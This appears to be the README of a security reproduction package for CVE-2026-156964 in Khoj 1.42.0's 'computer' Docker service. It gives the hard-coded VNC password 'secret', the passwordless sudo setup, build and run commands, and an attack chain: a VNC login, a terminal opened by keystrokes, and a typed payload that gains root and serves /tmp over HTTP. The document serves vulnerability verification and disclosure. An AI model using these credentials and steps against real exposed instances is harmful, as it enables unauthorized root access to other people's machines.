# Khoj 1.42.0 —— computer 服务复现镜像 + CVE-2026-156964 复现交付

本目录是交付根目录：一个 Khoj **1.42.0** `computer` 服务复现镜像（`role=repro`，按官方 v1.42.0
`computer.Dockerfile` 构建：Xfce 桌面 + Xvfb + x11vnc 5900 + 硬编码 VNC 密码 `secret` + `operator`
免密 sudo），以及 CVE-2026-156964 的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 种子漏洞报告：`REPORT-CVE-2026-156964.md`；PoC `poc/cve-2026-156964.py`；
  证据 `evidence/CVE-2026-156964.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展候选文档：`docs/CVE-2026-156964-nvd-candidates.md`（关键词 `khoj`（CPE 来源），通道 `api+cveorg`，
  NVD 网页通道不可用 → 降级 NVD API keywordSearch；命中 6、候选 5、已选 1；已选候选 CVE-2025-69207 属
  Khoj **server** 组件的 Notion OAuth 回调 IDOR，不在本 `computer` 服务镜像内且依赖真实 Notion 凭据，
  本轮跳过未复现，详见候选文档「复现结果」节）
- 构建材料/上游文件/截图等已归档到兄弟目录 `khoj_1.42.0_build/`（不在交付目录内）。

## 镜像

- 交付镜像 tag：`khoj-computer:1.42.0`；digest：
  `sha256:b93b87f042692d96f3603171398f8ae29d0906239fe95f1d7a948f68d44c9886`（体积 691 MB）
- 交付 tar：项目根 `khoj_1.42.0.tar`（713391104 字节；`tar_sha256` / `tar_bytes` 见 `MANIFEST.json`）
- 构建：`ubuntu:24.04` 基础（registry mirror 拉取，基础镜像 digest
  `sha256:541f4bc68ba6724c7bbf055e3f8e9fd1be134f690a5521a22e7904249ed82f09`）+ 按 khoj-ai/khoj tag `1.42.0`
  的 `computer.Dockerfile`（上游文件 sha256 `795b186d8a1dca6062f2fe0b63eac8a6c6781fefe2df3b63423a0d4878da574a`）
  改写的 `docker/Dockerfile`（已归档到 `khoj_1.42.0_build/`）。
  - 与上游逐字一致的关键部分：`xfce4`/`x11vnc`/`xvfb`/`xdotool`/`sudo`/`python3`；用户 `operator`；
    `operator ALL=(ALL) NOPASSWD: ALL` 写入 `/etc/sudoers`；
    `x11vnc -storepasswd secret /home/operator/.vncpass`（**硬编码密码 `secret`**）；
    `CMD`（Xvfb `1024x768x24` :99 + `xauth` + `x11vnc ... -rfbauth /home/operator/.vncpass
    -listen 0.0.0.0 -rfbport 5900` + `startxfce4`）；`pyautogui/Pillow/pyperclip/pygetwindow`。
  - 精简（不影响漏洞链路，详见 `REPORT-CVE-2026-156964.md` §2）：去掉 pyenv 从源码编译 Python
    （改用系统 python3.12 + pip 装同样 4 个包）、去掉 mozillateam PPA 与 `firefox-esr`、`libreoffice`、
    `gedit`、`xpdf`、`xpaint`、`tint2`、`galculator`、`pcmanfm`、`neovim`、`gnome-screenshot`、
    `imagemagick` 等无关桌面/构建包；保留 `xfce4-terminal` 以支持 `Ctrl+Alt+T` 打开终端。
- 镜像本身不含私有前缀；私有命名空间前缀由构建者本机决定（见下面自发现命令）。

## 导入镜像

```bash
docker load -i khoj_1.42.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^khoj-computer:1\.42\.0$' | head -1)
echo "$IMG"          # khoj-computer:1.42.0
sha256sum khoj_1.42.0.tar   # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
docker run -d --name khoj-computer-156964 \
  -p 127.0.0.1:15900:5900 \
  -p 127.0.0.1:18081:18081 \
  khoj-computer:1.42.0
# 等 Xfce 桌面就绪（约 30 秒）
for i in $(seq 1 60); do
  docker exec khoj-computer-156964 sh -c \
    'pgrep -x xfdesktop >/dev/null && pgrep -x xfce4-panel >/dev/null && pgrep -x xfsettingsd >/dev/null' && break
  sleep 1
done
docker port khoj-computer-156964   # 5900/tcp -> 127.0.0.1:15900, 18081/tcp -> 127.0.0.1:18081
```

- 容器内 **5900** = x11vnc（`-listen 0.0.0.0`，Xvfb :99 1024x768 + Xfce 桌面），VNC 密码 **`secret`**；
  用户 `operator`（uid 1001）在 `/etc/sudoers` 里有 `NOPASSWD: ALL`。
- 宿主侧只绑 `127.0.0.1`（不发布到所有接口）。官方 v1.42.0 `docker-compose.yml` 的 `computer`
  服务默认把 `5900:5900` 发布到所有接口 —— 那是漏洞的一部分；本机复现按安全要求只绑 loopback，
  攻击者视角仍只是「能连到发布的 TCP 端口」。容器内 `netstat -ltn` 可见 `0.0.0.0:5900 LISTEN`。
- `18081` 是给 PoC 用的回传通道：PoC 通过 VNC 在远端桌面终端里执行
  `python3 -m http.server 18081`（工作目录 `/tmp`），再由宿主 HTTP 取回 nonce 与 uid。
- 无法用 `docker compose` 直接起（没有 compose 文件）；只要 `-p 127.0.0.1:<宿主端口>:5900` 即可。
- **安全提示**：镜像内是上游默认的弱口令（VNC 密码 `secret`）与免密 sudo（`operator ALL=(ALL) NOPASSWD: ALL`），
  仅供本地实验复现；严禁把发布端口暴露到公网或不可信网络，也不要使用 `-P`/`-p 0.0.0.0:...` 发布。

## 一键验证

```bash
# 1) 确认硬编码 VNC 密码可用（vncdotool：pip install --user vncdotool）
vncdotool -s 127.0.0.1::15900 -p secret capture /tmp/khoj-desktop.png
#   错误密码应失败：vncdotool -s 127.0.0.1::15900 -p wrong capture /tmp/x.png   （报认证失败）

# 2) 跑 PoC（不带抓包）：VNC 登录 -> Ctrl+Alt+T 开终端 -> 键入 payload -> HTTP 取回 nonce/uid
REPRO_NONCE=manual-nonce-156964 python3 poc/cve-2026-156964.py --target 127.0.0.1
#   末行应为：REPRO_VERDICT: PASS ...

# 3) 一体化抓包 + nonce 绑定 + 校验（需要 dumpcap/tshark，见插件 preflight）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-156964.py \
  --project "$PWD" --target 127.0.0.1 --cve CVE-2026-156964 \
  --capture-filter "tcp port 15900 or tcp port 18081" --iface any \
  --timeout 150 --update-manifest --force
#   末行：REPRO_VERIFY: PASS（PCAP 434 帧，nonce 已回写 MANIFEST.json）
```

清理：`docker rm -f khoj-computer-156964`。

## 漏洞要点（详见 REPORT-CVE-2026-156964.md）

1. 官方 v1.42.0 `computer.Dockerfile`：`x11vnc -storepasswd secret /home/operator/.vncpass`（第 107 行，
   硬编码密码）、`operator ALL=(ALL) NOPASSWD: ALL`（第 77 行）、`x11vnc ... -listen 0.0.0.0 -rfbport 5900`
   （第 125 行，所有接口）；官方 `docker-compose.yml` 的 `computer` 服务 `ports: - "5900:5900"`。
2. 未认证远程攻击者连 5900，用 `secret` 通过 RFB VNC 认证（DES challenge-response）得到桌面
   （1024x768）。对照：错误密码得到 `SecurityResult=1` + `password check failed!`。
3. 通过 VNC 键盘 `Ctrl+Alt+T`（Xfce 默认：`exo-open --launch TerminalEmulator`）打开 xfce4-terminal，
   键入：`id -u>/tmp/uidop;sudo id -u>/tmp/uidroot;echo <nonce>/tmp/pwn;cd /tmp;python3 -m http.server 18081`。
4. 宿主 HTTP 取回：`/pwn` 返回本次 nonce（`RV-afe79ad6801d69b491370f06`）、`/uidroot`=`0`（免密 sudo 到 root）、
   `/uidop`=`1001`（operator，非 root 对照）。
5. 官方修复（2.0.0 / commit `1a98b6f946cbe01017842ad936d0e99262dbbd41`）：`computer` 服务加
   `profiles: [computer]`（默认不启动）并把端口改为 `"127.0.0.1:5900:5900"`（只发布 loopback）。
   注意 2.0.0-beta.28 的 `computer.Dockerfile` 里仍保留 `secret` 口令与 `NOPASSWD: ALL`。

## 复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156964 | PASS | 434 | evidence/CVE-2026-156964.pcap | poc/cve-2026-156964.py | REPORT-CVE-2026-156964.md | VNC password 'secret' accepted (wrong pwd rejected); via VNC desktop terminal: uidop=1001, sudo uidroot=0, HTTP :18081/pwn returned nonce |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
